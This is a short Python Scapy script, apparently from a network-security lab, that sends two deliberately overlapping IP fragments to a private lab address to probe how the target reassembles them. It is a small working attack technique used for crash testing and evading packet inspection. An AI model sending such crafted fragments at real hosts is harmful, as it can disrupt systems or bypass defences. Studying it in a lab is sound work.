from scapy.all import *

frag1 = IP(dst="10.9.0.5", id=12345, flags="MF", frag=0, proto=17) / \
        UDP(sport=4444, dport=9090) / \
        Raw(load="A" * 80)

frag2 = IP(dst="10.9.0.5", id=12345, flags=0, frag=10, proto=17) / \
        Raw(load="B" * 20)

send(frag1)
send(frag2)
print("Overlapping fragments sent")
